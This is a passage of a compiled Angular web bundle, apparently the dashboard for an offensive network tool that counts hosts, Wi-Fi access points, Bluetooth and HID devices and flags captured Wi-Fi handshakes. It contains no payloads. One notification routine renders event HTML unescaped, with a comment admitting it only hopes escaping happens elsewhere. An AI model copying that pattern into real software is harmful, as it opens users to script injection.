am9nWTJWdWRHVnlPMXh1ZlZ4dVhHNHZMeUJvZEhSd2N6b3ZMM04wWVdOcmIzWmxjbVpzYjNjdVkyOXRMM0YxWlhOMGFXOXVjeTgxTXprNE9UUTBOUzl1WjNndGRHOWhjM1J5TFhSdllYTjBMVzV2ZEMxemFHOTNhVzVuTFdsdUxXRnVaM1ZzWVhJdE4xeHVMblJ2WVhOMExXSnZiM1J6ZEhKaGNDMWpiMjF3WVhScFltbHNhWFI1TFdacGVDQjdYRzRnSUc5d1lXTnBkSGs2TVR0Y2JuMWNibHh1WkdsMkxuUnZZWE4wTFcxbGMzTmhaMlVnZTF4dUlDQWdJR1p2Ym5RdGMybDZaVG9nTVRCeVpXMGdJV2x0Y0c5eWRHRnVkRHRjYm4xY2JseHVMbkJwYm01bFpEcGhablJsY2lCN1hHNGdJQ0FnTHk4Z1ptOXVkQzFtWVcxcGJIazZJQ2RHYjI1MElFRjNaWE52YldVZ05TQkdjbVZsSnp0Y2JpQWdJQ0F2THlCbWIyNTBMWGRsYVdkb2REb2dPVEF3TzF4dUlDQWdJQzh2SUdOdmJuUmxiblE2SUNkY1hHWXdPR1FuTzF4dWZWeHVYRzR2THlCdmRtVnljbWxrWlNCMFpYaDBMVzExZEdWa1hHNHVibUYyWW1GeUxXUmhjbXNnTG01aGRtSmhjaTF1WVhZZ0xtRmpkR2wyWlQ0dWJtRjJMV3hwYm1zc0lDNXVZWFppWVhJdFpHRnlheUF1Ym1GMlltRnlMVzVoZGlBdWJtRjJMV3hwYm1zdVlXTjBhWFpsTENBdWJtRjJZbUZ5TFdSaGNtc2dMbTVoZG1KaGNpMXVZWFlnTG01aGRpMXNhVzVyTG5Ob2IzY3NJQzV1WVhaaVlYSXRaR0Z5YXlBdWJtRjJZbUZ5TFc1aGRpQXVjMmh2ZHo0dWJtRjJMV3hwYm1zZ2UxeHVJQ0FnSUhSbGVIUXRjMmhoWkc5M09pQXdJREp3ZUNBMWNIZ2djbWRpWVNnd0xEQXNNQ3d3TGpJMktTd2dNQ0F5Y0hnZ05YQjRJSEpuWW1Fb01Dd3dMREFzTUM0ek15azdYRzU5WEc1Y2JteHBMbkpsY0d4aGVVUmhkR1VnZTF4dUlDQWdJSEJoWkdScGJtY3RkRzl3T2lBME1IQjRPeUJjYmlBZ0lDQm1iMjUwTFhOcGVtVTZJQzQ0Y21WdE8xeHVmVnh1SWwxOSAqLyIsIi8qIENvbG9ycyAqL1xuLyogRm9udHMgKi9cbi8qIENvbG9ycyAqL1xuLyogRm9udHMgKi9cbi5tb25vIHtcbiAgZm9udC1mYW1pbHk6IFwiUm9ib3RvIE1vbm9cIiwgbW9ub3NwYWNlO1xufVxuXG4uYnRuLWFjdGlvbiB7XG4gIGZvbnQtd2VpZ2h0OiAxMDA7XG4gIGZvbnQtc2l6ZTogMC44cmVtO1xuICB3aGl0ZS1zcGFjZTogbm93cmFwO1xuICBwYWRkaW5nOiAwLjA1cmVtIDAuM3JlbTtcbiAgbGluZS1oZWlnaHQ6IDE7XG4gIGJvcmRlci1yYWRpdXM6IDAuMXJlbTtcbn1cblxuLmJ0bi10aW55IHtcbiAgZm9udC1zaXplOiAwLjdyZW0gIWltcG9ydGFudDtcbn1cblxuYnV0dG9uLmJ0bi1ldmVudCB7XG4gIGZvbnQtc2l6ZTogMC44cmVtO1xuICBwYWRkaW5nOiAwLjA1cmVtIDAuM3JlbTtcbiAgbGluZS1oZWlnaHQ6IDE7XG4gIGJvcmRlci1yYWRpdXM6IDAuMXJlbTtcbn1cblxuLm5hdmJhciB7XG4gIHBhZGRpbmc6IDAuMnJlbSAwO1xufVxuXG5AbWVkaWEgKG1pbi13aWR0aDogNzY4cHgpIHtcbiAgLm5hdmJhciB7XG4gICAgcGFkZGluZzogMC41cmVtIDA7XG4gIH1cbn1cbi5uYXZiYXIgLm5hdmJhci1uYXYge1xuICBkaXNwbGF5OiBibG9jaztcbiAgd2lkdGg6IDEwMCU7XG59XG5cbi5uYXZiYXIgLm5hdmJhci1uYXYgbGkubmF2LWl0ZW0ge1xuICBmbG9hdDogbGVmdDtcbiAgbWFyZ2luLWxlZnQ6IDVweDtcbn1cblxuQG1lZGlhIChtaW4td2lkdGg6IDc2OHB4KSB7XG4gIC5uYXZiYXIgLm5hdmJhci1uYXYgbGkubmF2LWl0ZW0ge1xuICAgIG1hcmdpbi1sZWZ0OiAxMHB4O1xuICB9XG59XG4ubmF2YmFyIC5uYXZiYXItbmF2IGxpLm5hdi1pdGVtOmZpcnN0IHtcbiAgbWFyZ2luLWxlZnQ6IDBweDtcbn1cblxuLm5hdmJhciAubmF2YmFyLW5hdiBsaS5yaWdodCB7XG4gIGZsb2F0OiByaWdodDtcbiAgbWFyZ2luLWxlZnQ6IDA7XG4gIG1hcmdpbi1yaWdodDogMTBweDtcbn1cblxuLm5hdmJhciAubmF2YmFyLW5hdiAubmF2LWxpbmsge1xuICB0ZXh0LWFsaWduOiBjZW50ZXI7XG4gIGRpc3BsYXk6IHRhYmxlLWNlbGw7XG4gIHZlcnRpY2FsLWFsaWduOiBtaWRkbGU7XG4gIHBhZGRpbmctdG9wOiAwO1xuICBwYWRkaW5nLWJvdHRvbTogMDtcbiAgaGVpZ2h0OiA1MHB4O1xufVxuXG5AbWVkaWEgKG1pbi13aWR0aDogNzY4cHgpIHtcbiAgLm5hdmJhciAubmF2YmFyLW5hdiAubmF2LWxpbmsge1xuICAgIGhlaWdodDogNzBweDtcbiAgfVxufVxuLm5hdmJhciAubmF2YmFyLW5hdiAubmF2LWxpbmsgLm5hdi10ZXh0IHtcbiAgZGlzcGxheTogbm9uZTtcbn1cblxuQG1lZGlhIChtaW4td2lkdGg6IDc2OHB4KSB7XG4gIC5uYXZiYXIgLm5hdmJhci1uYXYgLm5hdi1saW5rIC5uYXYtdGV4dCB7XG4gICAgZGlzcGxheTogaW5saW5lO1xuICB9XG59XG4ubmF2YmFyIC5uYXZiYXItbmF2IC5uYXYtbGluayA+ICpbY2xhc3NePWZhXSB7XG4gIGRpc3BsYXk6IGJsb2NrO1xuICBwb3NpdGlvbjogcmVsYXRpdmU7XG4gIHdpZHRoOiA0OHB4O1xuICBmb250LXNpemU6IDI0cHg7XG4gIHRvcDogMDtcbiAgbWFyZ2luOiAycHggYXV0byA0cHggYXV0bztcbiAgbGluZS1oZWlnaHQ6IDI0cHg7XG59XG5cbi5uYXZiYXIgLm5hdmJhci1uYXYgLm5hdi1saW5rID4gKltjbGFzc149ZmFdIC5iYWRnZSB7XG4gIGZvbnQtc2l6ZTogMC43NXJlbTtcbiAgcG9zaXRpb246IGFic29sdXRlO1xuICByaWdodDogMDtcbiAgdG9wOiAtN3B4O1xuICBmb250LWZhbWlseTogc2Fucy1zZXJpZjtcbn1cblxuI3Nlc3Npb25FcnJvciB7XG4gIHBhZGRpbmc6IDVweDtcbiAgYmFja2dyb3VuZC1jb2xvcjogIzM0M2E0MDtcbn1cblxuZGl2LmVycm9yLWhlYWRlciB7XG4gIGJhY2tncm91bmQtY29sb3I6ICNkMjMyMmQ7XG4gIGNvbG9yOiB3aGl0ZTtcbiAgYm9yZGVyLWJvdHRvbTogMXB4IHNvbGlkICNjMjIyMWQ7XG59XG5cbmRpdi5lcnJvci1ib2R5IHtcbiAgdGV4dC1hbGlnbjogY2VudGVyO1xufVxuXG4udG9hc3QtYm9vdHN0cmFwLWNvbXBhdGliaWxpdHktZml4IHtcbiAgb3BhY2l0eTogMTtcbn1cblxuZGl2LnRvYXN0LW1lc3NhZ2Uge1xuICBmb250LXNpemU6IDEwcmVtICFpbXBvcnRhbnQ7XG59XG5cbi5uYXZiYXItZGFyayAubmF2YmFyLW5hdiAuYWN0aXZlID4gLm5hdi1saW5rLCAubmF2YmFyLWRhcmsgLm5hdmJhci1uYXYgLm5hdi1saW5rLmFjdGl2ZSwgLm5hdmJhci1kYXJrIC5uYXZiYXItbmF2IC5uYXYtbGluay5zaG93LCAubmF2YmFyLWRhcmsgLm5hdmJhci1uYXYgLnNob3cgPiAubmF2LWxpbmsge1xuICB0ZXh0LXNoYWRvdzogMCAycHggNXB4IHJnYmEoMCwgMCwgMCwgMC4yNiksIDAgMnB4IDVweCByZ2JhKDAsIDAsIDAsIDAuMzMpO1xufVxuXG5saS5yZXBsYXlEYXRlIHtcbiAgcGFkZGluZy10b3A6IDQwcHg7XG4gIGZvbnQtc2l6ZTogMC44cmVtO1xufVxuXG4iXX0= */"

/***/ }),

/***/ "./src/app/components/main-header/main-header.component.ts":
/*!*****************************************************************!*\
  !*** ./src/app/components/main-header/main-header.component.ts ***!
  \*****************************************************************/
/*! exports provided: MainHeaderComponent */
/***/ (function(module, __webpack_exports__, __webpack_require__) {

"use strict";
__webpack_require__.r(__webpack_exports__);
/* harmony export (binding) */ __webpack_require__.d(__webpack_exports__, "MainHeaderComponent", function() { return MainHeaderComponent; });
/* harmony import */ var tslib__WEBPACK_IMPORTED_MODULE_0__ = __webpack_require__(/*! tslib */ "./node_modules/tslib/tslib.es6.js");
/* harmony import */ var _angular_core__WEBPACK_IMPORTED_MODULE_1__ = __webpack_require__(/*! @angular/core */ "./node_modules/@angular/core/fesm5/core.js");
/* harmony import */ var _angular_router__WEBPACK_IMPORTED_MODULE_2__ = __webpack_require__(/*! @angular/router */ "./node_modules/@angular/router/fesm5/router.js");
/* harmony import */ var ngx_toastr__WEBPACK_IMPORTED_MODULE_3__ = __webpack_require__(/*! ngx-toastr */ "./node_modules/ngx-toastr/fesm5/ngx-toastr.js");
/* harmony import */ var _services_api_service__WEBPACK_IMPORTED_MODULE_4__ = __webpack_require__(/*! ../../services/api.service */ "./src/app/services/api.service.ts");
/* harmony import */ var _event_event_component__WEBPACK_IMPORTED_MODULE_5__ = __webpack_require__(/*! ../event/event.component */ "./src/app/components/event/event.component.ts");






var MainHeaderComponent = /** @class */ (function () {
    function MainHeaderComponent(api, router, toastr, resolver, injector) {
        this.api = api;
        this.router = router;
        this.toastr = toastr;
        this.resolver = resolver;
        this.injector = injector;
        this.apiFirstUpdate = true;
        this.rest = null;
        this.counters = {
            events: 0,
            hosts: 0,
            aps: 0,
            ble: 0,
            bluetooth: 0,
            findings: 0,
            hid: 0,
            gps: 0,
            caplets: 0,
            running: 0
        };
        this.subscriptions = [];
        this.modNotificationCache = {};
        this.updateSession(this.api.session);
        this.updateEvents(this.api.events, true);
    }
    MainHeaderComponent.prototype.skipError = function (error) {
        return false;
    };
    MainHeaderComponent.prototype.ngOnInit = function () {
        var _this = this;
        this.subscriptions = [
            this.api.onNewData.subscribe(function (session) {
                _this.updateSession(session);
            }),
            this.api.onNewEvents.subscribe(function (events) {
                _this.updateEvents(events, _this.apiFirstUpdate);
                _this.apiFirstUpdate = false;
            }),
            this.api.onSessionError.subscribe(function (error) {
                console.error("session error", error);
                _this.apiFirstUpdate = true;
                _this.sessionError = error;
            }),
            this.api.onCommandError.subscribe(function (error) {
                console.error("command error", error);
                _this.commandError = error;
                $('#commandError').modal('show');
            })
        ];
    };
    MainHeaderComponent.prototype.ngOnDestroy = function () {
        for (var i = 0; i < this.subscriptions.length; i++) {
            this.subscriptions[i].unsubscribe();
        }
        this.subscriptions = [];
    };
    MainHeaderComponent.prototype.updateSession = function (session) {
        this.rest = this.api.module('api.rest');
        this.sessionError = null;
        if (!session) {
            return;
        }
        this.counters.hosts = (session.lan && session.lan['hosts'] && session.lan['hosts'].length) || 0;
        this.counters.aps = (session.wifi && session.wifi['aps'] && session.wifi['aps'].length) || 0;
        this.counters.ble = (session.ble && session.ble['devices'] && session.ble['devices'].length) || 0;
        this.counters.bluetooth = (((session.bluetooth && session.bluetooth.br_devices) || []).length +
            ((session.bluetooth && session.bluetooth.le_devices) || []).length);
        this.counters.findings = (session.findings && session.findings.items && session.findings.items.length) || 0;
        this.counters.hid = (session.hid && session.hid['devices'] && session.hid['devices'].length) || 0;
        this.counters.gps = this.api.module('gps') && this.api.module('gps').running ? (session.gps.NumSatellites || 0) : 0;
        this.counters.caplets = (session.caplets && session.caplets.length) || 0;
        this.counters.running = (session.modules || []).filter(function (m) { return m.running; }).length;
    };
    MainHeaderComponent.prototype.eventCacheKey = function (event) {
        var key = event.tag + "::";
        if (typeof event.data == 'string')
            key += event.data + "::";
        else
            key += "{}::";
        key += event.time;
        return key;
    };
    MainHeaderComponent.prototype.eventHTML = function (event) {
        // reuse the EventComponent at runtime to get the same HTML
        // we'd have in the event table ... reusability FTW ^_^
        var factory = this.resolver.resolveComponentFactory(_event_event_component__WEBPACK_IMPORTED_MODULE_5__["EventComponent"]);
        var component = factory.create(this.injector);
        component.instance.event = event;
        component.changeDetectorRef.detectChanges();
        return component.location.nativeElement.innerHTML;
    };
    MainHeaderComponent.prototype.isTrackedEvent = function (event) {
        // modules start and stop events
        if (event.tag.indexOf('mod.') == 0)
            return true;
        // generic logs (but not the syn.scan progress or hid payloads)
        if (event.tag == 'sys.log' && event.data.Message.indexOf('syn.scan') == -1 && event.data.Message.indexOf('payload for') == -1)
            return true;
        // some recon module got a new target
        // if( event.tag.indexOf('.new') != -1 && event.tag != 'wifi.client.new' )
        // return true;
        // wifi l00t
        if (event.tag == 'wifi.client.handshake')
            return true;
        if (event.tag == 'wifi.audit.finding' || event.tag == 'ble.audit.finding')
            return true;
        if (event.tag.indexOf('bluetooth.stream.') == 0)
            return true;
        return false;
    };
    MainHeaderComponent.prototype.eventClass = function (event) {
        if (event.tag == 'mod.started' || event.tag.indexOf('.new') != -1)
            return 'toast-success';
        else if (event.tag == 'mod.stopped' || event.tag == 'wifi.client.handshake')
            return 'toast-warning';
        else if (event.tag == 'wifi.audit.finding' || event.tag == 'ble.audit.finding')
            return 'toast-warning';
        else if (event.tag == 'bluetooth.stream.error')
            return 'toast-error';
        else if (event.tag == 'sys.log') {
            if (event.data.Level == 3 /* WARNING */)
                return 'toast-warning';
            else if (event.data.Level == 4 /* ERROR */ || event.data.Level == 5 /* FATAL */)
                return 'toast-error';
        }
        return 'toast-info';
    };
    MainHeaderComponent.prototype.handleTrackedEvent = function (event, firstUpdate) {
        // since we're constantly polling for /api/events and we'll
        // end up getting the same events we already shown in multiple
        // requests, we need to "cache" this information to avoid showing
        // the same notification more than once.
        var evKey = this.eventCacheKey(event);
        if (evKey in this.modNotificationCache === false) {
            this.modNotificationCache[evKey] = true;
            // first time we get the event we don't want to notify the user,
            // otherwise dozens of notifications might be generated after
            // a page refresh
            if (firstUpdate == false && !this.api.module('api.rest').state.replaying) {
                this.toastr.show(this.eventHTML(event), event.tag, {
                    // any dangerous stuff should already be escaped by the 
                    // EventComponent anyway ... i hope ... ... i hope ...
                    enableHtml: true,
                    toastClass: 'ngx-toastr ' + this.eventClass(event)
                });
            }
        }
    };
    MainHeaderComponent.prototype.updateEvents = function (events, firstUpdate) {
        if (firstUpdate === void 0) { firstUpdate = false; }
        this.sessionError = null;
        this.counters.events = events.length;
        if (this.counters.events == 0) {
            this.toastr.clear();
        }
        else {
            for (var i = 0; i < this.counters.events; i++) {
                var event_1 = events[i];
                if (this.isTrackedEvent(event_1)) {
                    this.handleTrackedEvent(event_1, firstUpdate);
                }
            }
        }
    };
    MainHeaderComponent.prototype.logout = function () {
        this.api.logout();
        this.router.navigateByUrl("/login");
    };
    MainHeaderComponent = tslib__WEBPACK_IMPORTED_MODULE_0__["__decorate"]([
        Object(_angular_core__WEBPACK_IMPORTED_MODULE_1__["Component"])({
            selector: 'ui-main-header',
            template: __webpack_require__(/*! ./main-header.component.html */ "./src/app/components/main-header/main-header.component.html"),
            styles: [__webpack_require__(/*! ./main-header.component.scss */ "./src/app/components/main-header/main-header.component.scss")]
        }),
        tslib__WEBPACK_IMPORTED_MODULE_0__["__metadata"]("design:paramtypes", [_services_api_service__WEBPACK_IMPORTED_MODULE_4__["ApiService"],
            _angular_router__WEBPACK_IMPORTED_MODULE_2__["Router"],
            ngx_toastr__WEBPACK_IMPORTED_MODULE_3__["ToastrService"],
            _angular_core__WEBPACK_IMPORTED_MODULE_1__["ComponentFactoryResolver"],
            _angular_core__WEBPACK_IMPORTED_MODULE_1__["Injector"]])
    ], MainHeaderComponent);
    return MainHeaderComponent;
}());



/***/ }),

/***/ "./src/app/components/modicon.pipe.ts":
/*!********************************************!*\
  !*** ./src/app/components/modicon.pipe.ts ***!
  \********************************************/
/*! exports provided: ModIconPipe */
/***/ (function(module, __webpack_exports__, __webpack_require__) {

"use strict";
__webpack_require__.r(__webpack_exports__);
/* harmony export (binding) */ __webpack_require__.d(__webpack_exports__, "ModIconPipe", function() { return ModIconPipe; });
/* harmony import */ var tslib__WEBPACK_IMPORTED_MODULE_0__ = __webpack_require__(/*! tslib */ "./node_modules/tslib/tslib.es6.js");
/* harmony import */ var _angular_core__WEBPACK_IMPORTED_MODULE_1__ = __webpack_require__(/*! @angular/core */ "./node_modules/@angular/core/fesm5/core.js");


var ModIconPipe = /** @class */ (function () {
    function ModIconPipe() {
    }
    ModIconPipe.prototype.transform = function (name) {
        if (name == 'caplets')
            return 'scroll';
        else if (name == 'hid')
            return 'keyboard';
        else if (name == 'wifi')
            return 'wifi';
        else if (name.indexOf('bt.') === 0)
            return 'bluetooth-b';
        else if (name.indexOf('.audit') != -1)
            return 'shield-alt';
        else if (name == 'gps')
            return 'globe';
        else if (name == 'update')
            return 'download';
        else if (name.indexOf('proxy') != -1)
            return 'filter';
        else if (name.indexOf('server') != -1)
            return 'server';
        else if (name.indexOf('recon') != -1)
            return 'eye';
        else if (name.indexOf('spoof') != -1)
            return 'radiation';
        else if (name.indexOf('net.') === 0)
            return 'network-wired';
        return 'tools';
    };
    ModIconPipe = tslib__WEBPACK_IMPORTED_MODULE_0__["__decorate"]([
        Object(_angular_core__WEBPACK_IMPORTED_MODULE_1__["Pipe"])({ name: 'modicon' })
    ], ModIconPipe);
    return ModIconPipe;
}());



/***/ }),

/***/ "./src/app/components/omnibar/omnibar.component.html":
/*!***********************************************************!*\
  !*** ./src/app/components/omnibar/omnibar.component.html ***!
  \***********************************************************/
/*! no static exports found */
/***/ (function(module, exports) {

module.exports = "<div class=\"omnibar collapse\" [class.show]=\"api.settings.omnibar\" id=\"omniCollapse\">\r\n\r\n  <div *ngIf=\"withCmd\" class=\"row\">\r\n\r\n    <div *ngIf=\"rest.state.replaying\" class=\"col-md-12\">\r\n      <div class=\"input-group input-group-sm\">\r\n        \r\n        <button \r\n            *ngIf=\"rest.state.replaying\"\r\n             type=\"button\" \r\n             class=\"btn btn-dark btn-sm\" \r\n             placement=\"right\" \r\n             ngbTooltip=\"{{ api.isPaused() ? 'Continue' : 'Pause' }} replay.\"\r\n             (click)=\"api.paused = !api.paused\">\r\n          <i *ngIf=\"api.isPaused()\" class=\"fas fa-play\"></i>\r\n          <i *ngIf=\"!api.isPaused()\" class=\"fas fa-pause\"></i>\r\n        </button>\r\n\r\n        <button \r\n           type=\"button\" \r\n           class=\"btn btn-dark btn-sm\" \r\n           placement=\"right\" \r\n           ngbTooltip=\"Stop replay.\"\r\n           (click)=\"stopReplaying()\">\r\n          <i class=\"fas fa-stop\"></i>\r\n        </button>\r\n\r\n        <button class=\"btn btn-dark btn-sm\" ngbTooltip=\"Replaying {{ api.session.polled_at | date:'short' }}\">\r\n          {{ curReplaytime() | rectime }}\r\n        </button>\r\n\r\n        <input \r\n         type=\"range\" \r\n         id=\"replayRange\"\r\n         class=\"custom-range\" \r\n         (change)=\"setReplayFrame($event.target.value)\" \r\n         min=\"0\" \r\n         max=\"{{ rest.state.rec_frames }}\" \r\n         value=\"{{ rest.state.rec_cur_frame }}\">\r\n\r\n        <button class=\"btn btn-dark btn-sm\">\r\n          {{ rest.state.rec_time | rectime }}\r\n        </button>\r\n\r\n      </div>\r\n    </div>\r\n\r\n    <div class=\"col-md-12\" *ngIf=\"!rest.state.replaying\">\r\n      <div class=\"input-group input-group-sm\">\r\n\r\n        <button \r\n           *ngIf=\"rest.state.recording\"\r\n           type=\"button\" \r\n           class=\"btn btn-dark btn-sm\" \r\n           ngbTooltip=\"Stop recording the session.\" \r\n           placement=\"right\" \r\n           (click)=\"stopRecording()\">\r\n          <i class=\"fas fa-stop\"></i>\r\n          {{ rest.state.rec_time | rectime }}\r\n        </button>\r\n\r\n        <button *ngIf=\"rest.state.loading\" class=\"btn btn-sm btn-dark\" disabled>\r\n          loading ...\r\n        </button>\r\n\r\n        <div ngbDropdown *ngIf=\"withLimit && !rest.state.recording && !rest.state.replaying && !rest.state.loading\">\r\n          <button ngbDropdownToggle \r\n           ngbTooltip=\"Record or replay the session.\"\r\n           placement=\"right\"\r\n           class=\"btn btn-dark btn-sm\">\r\n            <i class=\"fas fa-video\"></i>\r\n          </button>\r\n\r\n          <div ngbDropdownMenu class=\"menu-dropdown\">\r\n            <ul>\r\n              <li>\r\n                <a (click)=\"showRecordModal()\">\r\n                  <i class=\"fas fa-circle\" style=\"color: darkred\"></i> Record Session\r\n                </a>\r\n              </li>\r\n              <li>\r\n                <a (click)=\"showReplayModal()\">\r\n                  <i class=\"fas fa-folder-open\"></i> Replay\r\n                </a>\r\n              </li>\r\n            </ul>\r\n          </div>\r\n        </div>\r\n\r\n        <button \r\n           type=\"button\" \r\n           class=\"btn btn-dark btn-sm\" \r\n           ngbTooltip=\"{{ api.isPaused() ? 'Resume API polling.' : 'Pause API polling and freeze the UI for editing.' }}\" \r\n           placement=\"right\" \r\n           (click)=\"api.paused = !api.paused\">\r\n          <i *ngIf=\"api.isPaused()\" class=\"fas fa-play\"></i>\r\n          <span *ngIf=\"!api.isPaused()\">\r\n            {{ api.ping }}ms\r\n          </span>\r\n        </button>\r\n\r\n        <button \r\n           *ngIf=\"clearCmd\" \r\n           type=\"button\" \r\n           class=\"btn btn-dark btn-sm\" \r\n           ngbTooltip=\"Clear records from the current view.\" \r\n           placement=\"right\" \r\n           (click)=\"onClearClicked()\">\r\n          <i class=\"fas fa-trash-alt\"></i>\r\n        </button>\r\n\r\n        <ng-container *ngIf=\"withLimit\">\r\n          <select \r\n              (change)=\"api.settings.events = $event.target.value\" \r\n              placement=\"right\"\r\n              ngbTooltip=\"Set how many events to display.\">\r\n            <option value=\"15\" [selected]=\"api.settings.events == 15\">15</option>\r\n            <option value=\"25\" [selected]=\"api.settings.events == 25\">25</option>\r\n            <option value=\"50\" [selected]=\"api.settings.events == 50\">50</option>\r\n            <option value=\"100\" [selected]=\"api.settings.events == 100\">100</option>\r\n            <option value=\"500\" [selected]=\"api.settings.events == 500\">500</option>\r\n          </select>\r\n        </ng-container>\r\n\r\n        <ng-container *ngIf=\"withIfaces\">\r\n          <span \r\n            *ngIf=\"ifaces.length == 0\" \r\n            ngbTooltip=\"No compatible interfaces found. Disconnect from any network the wireless interface you want to use for scanning.\"\r\n            placement=\"right\"\r\n            class=\"badge badge-warning\" \r\n            style=\"margin: 3px; padding-top:7px\">\r\n            <i class=\"fas fa-exclamation-triangle\"></i>\r\n          </span>\r\n          <select \r\n              id=\"wifiiface\"\r\n              *ngIf=\"ifaces.length > 0\"\r\n              [disabled]=\"api.module('wifi').running\" \r\n              (change)=\"onSetWifiInterface($event.target.value)\" \r\n              ngbTooltip=\"Change the wifi.interface parameter.\">\r\n            <option \r\n                *ngFor=\"let iface of ifaces\" \r\n                value=\"{{ iface.name }}\"\r\n                [selected]=\"isWifiIface(iface)\"\r\n                >{{ iface.name }}</option>\r\n          </select>\r\n        </ng-container>\r\n\r\n        <span *ngFor=\"let mod of modules | keyvalue\">\r\n          <button \r\n            type=\"button\" \r\n            class=\"btn btn-dark btn-sm\" \r\n            ngbTooltip=\"{{(enabled[mod.key] ? 'Stop ' : 'Start ') + mod.key + ' module.'}}\" \r\n            placement=\"right\" \r\n            (click)=\"onModuleToggleClicked(mod)\">\r\n            <i *ngIf=\"enabled[mod.key]\" class=\"fas fa-stop\"></i>\r\n            <i *ngIf=\"!enabled[mod.key]\" class=\"fas fa-play\"></i>\r\n          </button>\r\n        </span>\r\n\r\n        <div class=\"input-group-prepend\">\r\n          <span class=\"input-group-text\">\r\n            <i class=\"fas fa-terminal\"></i>\r\n          </span>\r\n        </div>\r\n        <input [ngbTypeahead]=\"searchCommand\" [(ngModel)]=\"cmd\" id=\"cmd\" (keyup.enter)=\"onCmd()\" type=\"text\" class=\"form-control\" placeholder=\"Command bar ...\" aria-label=\"Command bar ...\"/>\r\n\r\n        <button \r\n           type=\"button\" \r\n           class=\"btn btn-dark btn-sm\" \r\n           ngbTooltip=\"Hide Omnibar\" \r\n           placement=\"left\" \r\n           (click)=\"api.settings.omnibar = false\">\r\n          <i class=\"far fa-caret-square-up\"></i>\r\n        </button>\r\n      </div>\r\n    </div>\r\n  </div>\r\n\r\n  <div class=\"row\">\r\n    <div class=\"col-md-12\">\r\n      <div class=\"input-group input-group-sm\">\r\n        <input [(ngModel)]=\"svc.query\" type=\"text\" class=\"form-control\" placeholder=\"Search ...\" aria-label=\"Search\"/>\r\n      </div>\r\n    </div>\r\n  </div>\r\n\r\n</div>\r\n\r\n<div id=\"recordModal\" class=\"modal fade\" tabindex=\"-1\" role=\"dialog\" aria-labelledby=\"recordModalTitle\">\r\n  <div class=\"modal-dialog\" role=\"document\">\r\n    <div class=\"modal-content\">\r\n      <div class=\"modal-header\">\r\n        <div class=\"modal-title\">\r\n          <h5 id=\"recordModalTitle\">Record File</h5>\r\n        </div>\r\n        <button type=\"button\" class=\"close\" data-dismiss=\"modal\" aria-label=\"Close\">\r\n          <span aria-hidden=\"true\">&times;</span>\r\n        </button>\r\n      </div>\r\n      <div class=\"modal-body\">\r\n        <form (ngSubmit)=\"doRecord()\">\r\n          <div class=\"form-group row\">\r\n            <div class=\"col\">\r\n              <input type=\"text\" class=\"form-control\" id=\"recordFile\" value=\"\">\r\n            </div>\r\n          </div>\r\n          <div class=\"text-right\">\r\n            <button type=\"submit\" class=\"btn btn-dark\">Start Recording</button>\r\n          </div>\r\n        </form>\r\n      </div>\r\n    </div>\r\n  </div>\r\n</div>\r\n\r\n<div id=\"loadingModal\" class=\"modal fade\" data-backdrop=\"static\" data-keyboard=\"false\" tabindex=\"-1\" role=\"dialog\" aria-labelledby=\"loadingModalTitle\">\r\n  <div class=\"modal-dialog\" role=\"document\">\r\n    <div class=\"modal-content\">\r\n      <div class=\"modal-body\">\r\n          Loading session from {{ rest.state.rec_filename.split('/').pop() }} ...\r\n          <br>\r\n          <br/>\r\n          <ngb-progressbar \r\n            type=\"success\" \r\n            [value]=\"rest.state.load_progress\"\r\n            [striped]=\"true\" \r\n            [animated]=\"true\">\r\n              <i>{{ rest.state.load_progress | number:'1.0-0' }}%</i>\r\n          </ngb-progressbar>\r\n      </div>\r\n    </div>\r\n  </div>\r\n</div>\r\n\r\n<div id=\"replayModal\" class=\"modal fade\" tabindex=\"-1\" role=\"dialog\" aria-labelledby=\"replayModalTitle\">\r\n  <div class=\"modal-dialog\" role=\"document\">\r\n    <div class=\"modal-content\">\r\n      <div class=\"modal-header\">\r\n        <div class=\"modal-title\">\r\n          <h5 id=\"replayModalTitle\">Replay Session File</h5>\r\n        </div>\r\n        <button type=\"button\" class=\"close\" data-dismiss=\"modal\" aria-label=\"Close\">\r\n          <span aria-hidden=\"true\">&times;</span>\r\n        </button>\r\n      </div>\r\n      <div class=\"modal-body\">\r\n        <form (ngSubmit)=\"doReplay()\">\r\n          <div class=\"form-group row\">\r\n            <div class=\"col\">\r\n              <input type=\"text\" class=\"form-control\" id=\"replayFile\" value=\"\">\r\n            </div>\r\n          </div>\r\n          <div class=\"text-right\">\r\n            <button type=\"submit\" class=\"btn btn-dark\">Replay</button>\r\n          </div>\r\n        </form>\r\n      </div>\r\n    </div>\r\n  </div>\r\n</div>\r\n\r\n"

/***/ }),

/***/ "./src/app/components/omnibar/omnibar.component.scss":
/*!***********************************************************!*\
  !*** ./src/app/components/omnibar/omnibar.component.scss ***!
  \***********************************************************/
/*! no static exports found */
/***/ (function(module, exports) {

module.exports = ".omnibar {\n  padding: 5px;\n  padding-top: 0;\n  background-color: #343a40;\n  padding-bottom: 10px;\n}\n\n.omnibar button {\n  background-color: #333;\n  color: #999;\n}\n\n.omnibar input,\n.omnibar select,\n.omnibar label {\n  background-color: #333;\n  border: 1px solid #353535;\n  color: #aaa;\n}\n\n.omnibar select {\n  font-size: 0.8rem;\n}\n\n.omnibar .input-group-text {\n  border: 1px solid #353535;\n  background-color: #333;\n  color: #999;\n}\n\n.input-group > .custom-range {\n  display: block;\n  height: calc(2.25rem + 2px);\n  padding: 0 0.75rem;\n  font-size: 1rem;\n  line-height: 1.5;\n  background-clip: padding-box;\n  border-radius: 0.25rem;\n  transition: box-shadow 0.15s ease-in-out;\n}\n\n.input-group > .custom-range {\n  position: relative;\n  flex: 1 1 auto;\n  width: 1%;\n  margin-bottom: 0;\n}\n\n.input-group > .custom-range:focus {\n  z-index: 3;\n}\n\n.input-group-sm > .custom-range {\n  height: calc(1.8125rem + 2px);\n  padding: 0 0.5rem;\n  font-size: 0.875rem;\n  line-height: 1.5;\n  border-radius: 0.2rem;\n}\n\n.input-group-lg > .custom-range {\n  height: calc(2.875rem + 2px);\n  padding-left: 0 1rem;\n  font-size: 1.25rem;\n  line-height: 1.5;\n  border-radius: 0.3rem;\n}\n\n.input-group > .custom-range:not(:last-child) {\n  border-top-right-radius: 0;\n  border-bottom-right-radius: 0;\n}\n\n.input-group > .custom-range:not(:first-child) {\n  border-top-left-radius: 0;\n  border-bottom-left-radius: 0;\n}\n\n\n/*# 